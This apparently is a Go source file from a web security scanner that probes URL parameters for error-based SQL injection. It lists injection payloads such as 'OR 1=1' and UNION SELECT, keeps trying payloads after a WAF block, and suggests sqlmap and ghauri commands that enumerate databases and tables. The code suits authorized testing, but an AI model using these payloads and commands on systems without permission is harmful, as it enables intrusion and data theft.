package probes

import (
	"fmt"
	"net/url"
	"strings"

	"github.com/user/vantage/core"
)

// sqliPayloads are the error-based injection strings tried in order.
// They are URL-encoded by the probe before injection.
var sqliPayloads = []string{
	"'",
	"''",
	"1'1",
	"1 AND 1=2--",
	"1 OR 1=1--",
	"1) OR (1=1)--",
	"' OR '1'='1",
	"1 UNION SELECT NULL--",
	"1; SELECT SLEEP(0)--",
}

// SQLiProbe runs error-based SQL injection detection.
type SQLiProbe struct{}

func (p *SQLiProbe) Name() string { return "sqli_error_based" }

func (p *SQLiProbe) Run(sess *core.Session, h core.Hypothesis, ex *ProbeExecutor) (Result, error) {
	res := Result{ProbeType: p.Name(), Target: h.Endpoint}

	anomaly, err := core.NewAnomalyDetector()
	if err != nil {
		return res, fmt.Errorf("anomaly detector: %w", err)
	}

	// Parse the endpoint URL.
	u, err := url.Parse(h.Endpoint)
	if err != nil {
		return res, fmt.Errorf("parse endpoint: %w", err)
	}

	params := u.Query()
	if len(params) == 0 {
		res.Anomaly = AnomalyNeutral
		return res, nil
	}

	// Try each parameter × each payload.
	for param := range params {
		for _, payload := range sqliPayloads {
			testURL := injectParam(u, param, payload)

			body, statusCode, fetchErr := ex.Fetch(testURL)
			ar := anomaly.Analyze("sqli", body, statusCode, fetchErr)

			switch ar.Type {
			case core.AnomalyFatal:
				res.Anomaly = core.AnomalyFatal
				res.Evidence = fmt.Sprintf("fatal on param %q payload %q: %s", param, payload, ar.Pattern)
				return res, nil

			case core.AnomalyWAFBlock:
				res.Anomaly = core.AnomalyWAFBlock
				res.Evidence = fmt.Sprintf("WAF block on param %q payload %q: %s", param, payload, ar.Pattern)
				// Continue trying — a different payload might bypass.
				continue

			case core.AnomalyExpected:
				res.Confirmed = true
				res.Anomaly = core.AnomalyExpected
				res.Evidence = fmt.Sprintf("SQL error on param %q with payload %q — matched: %s",
					param, payload, ar.Pattern)
				res.RawOutput = truncate(body, 500)
				return res, nil
			}
		}
	}

	// All payloads exhausted without confirmation.
	if res.Anomaly == "" {
		res.Anomaly = AnomalyNeutral
	}
	return res, nil
}

// injectParam returns the URL string with the given parameter replaced by payload.
func injectParam(base *url.URL, param, payload string) string {
	u := *base
	q := u.Query()
	q.Set(param, payload)
	u.RawQuery = q.Encode()
	return u.String()
}

// truncate returns at most n characters of s.
func truncate(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}

// AnomalyNeutral re-exported for convenience inside this package.
const AnomalyNeutral = core.AnomalyNeutral

// nextStepsSQLi generates next-step suggestions for a confirmed SQLi finding.
func nextStepsSQLi(endpoint string) []string {
	sp := strings.Replace(endpoint, "&", "\\&", -1)
	return []string{
		fmt.Sprintf("sqlmap -u '%s' --dbs --batch", sp),
		fmt.Sprintf("sqlmap -u '%s' --tables --batch --level=3 --risk=2", sp),
		fmt.Sprintf("ghauri -u '%s' --dbs", sp),
	}
}
